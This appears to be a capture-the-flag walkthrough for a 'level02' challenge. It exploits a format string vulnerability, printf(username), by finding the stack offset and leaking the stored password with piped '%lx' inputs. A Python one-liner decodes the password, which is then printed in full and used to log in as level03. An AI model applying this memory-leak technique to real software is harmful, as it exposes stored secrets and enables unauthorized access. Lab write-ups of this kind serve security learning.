## ================= Level02 Walkthrough =================

## Step 1 - Reverse Engineering

After reconstructing the assembly, the important part of the program becomes:
```plaintext
printf("--[ Username: ");
fgets(username, 100, stdin);
printf("--[ Password: ");
fgets(password, 100, stdin);

...

if (strncmp(real_password, password, 41) == 0)
{
    printf("Greetings, %s!\n", username);
    system("/bin/sh");
}
else
{
    printf(username);
    puts(" does not have access!");
}
```
Immediately one line should attract our attention:

printf(username);

Instead of

printf("%s", username);

our input is directly used as the format string.

This is a classic Format String Vulnerability.

------------------------------------------------------------
## Step 2 - Understanding the Vulnerability

Suppose we enter

> Hello

The program executes

printf("Hello");

which is harmless.

However, if we enter

> %x %x %x %x

the program executes

> printf("%x %x %x %x");

Since none were supplied, it starts reading whatever values already exist in memory.

This allows us to leak memory.

-------------------------------------------------------------------
## Step 3 - Finding Our Offset

We first need to know where our own input appears from printf''s point of view.

We enter:

> ABCDEFGH %28$lx %29$lx %30$lx %31$lx

Output:
```plaintext
ABCDEFGH
4847464544434241
20786c2438322520
2520786c24393225
...
```
The first value

> 4847464544434241

is simply

> ABCDEFGH

stored as a 64-bit integer.

This tells us that

our input begins at argument 28.

This offset is important because every %n$... specifier is indexed relative to it.

---------------------------------------------------------------------
## Step 4 - Locating the Password

During the reverse engineering phase we reconstructed the stack layout.

```plaintext
rbp-0x110   input_password

rbp-0xa0    password_from_file

rbp-0x70    username
```
So:

username

is located 0x30 bytes (48 bytes) above

password_from_file

-------------------------------------------------------
## Step 5 - Computing the Password Offset

Each `%lx` prints one `64-bit` value.

A 64-bit value occupies

> 8 bytes

The password is

> 48 bytes

before our username.

Therefore

> 48 / 8 = 6

qwords separate them.

Since our username begins at

> argument `28`

the password begins at

> 28 - 6 = 22

Therefore:

22
23
24
25
26

cover

> 5 × 8 = 40 bytes

which is almost exactly the password length (41 bytes including the final character).

--------------------------------------------------------
## Step 6 - Dumping the Password

We now print those arguments.

> (echo '%22$lx %23$lx %24$lx %25$lx %26$lx'; echo test) | ./level02

Output:
```plaintext
0x756e505234376848
0x45414a3561733951
0x377a7143574e6758
0x354a35686e475873
0x48336750664b394d
```
These values are not hexadecimal numbers.

They are simply the password interpreted as 64-bit integers.

---------------------------------------------------------
## Step 7 - Restoring the Original String

The leaked values are not memory addresses.

Each `%lx` prints an **8-byte (64-bit)** value interpreted as an unsigned long.

For example, the first leaked value is:

> 0x756e505234376848

Split it into bytes:

> 75 6e 50 52 34 37 68 48

Since x86-64 uses **little-endian**, the bytes are stored in reverse order in memory.

Reversing them gives:

> 48 68 37 34 52 50 6e 75

Converting each byte to ASCII:
```plaintext
| Hex | ASCII |
|-----|-------|
| 48 | H |
| 68 | h |
| 37 | 7 |
| 34 | 4 |
| 52 | R |
| 50 | P |
| 6e | n |
| 75 | u |
```
produces

> Hh74RPnu

Repeating this process for the remaining four leaked values reconstructs the entire password.

Instead of decoding every 8-byte chunk manually, we can automate the process with Python:
```plaintext
python -c 'import struct;print "".join([struct.pack("<Q",x) for x in [0x756e505234376848,0x45414a3561733951,0x377a7143574e6758,0x354a35686e475873,0x48336750664b394d]])'
```
Output:

> Hh74RPnuQ9sa5JAEXgNWCqz7sXGnh5J5M9KfPg3H

---------------------------------------------------------
## Step 8 - Become level03

Simply authenticate using the recovered password.

su level03

Password:

Hh74RPnuQ9sa5JAEXgNWCqz7sXGnh5J5M9KfPg3H

----------------------------------------------------------
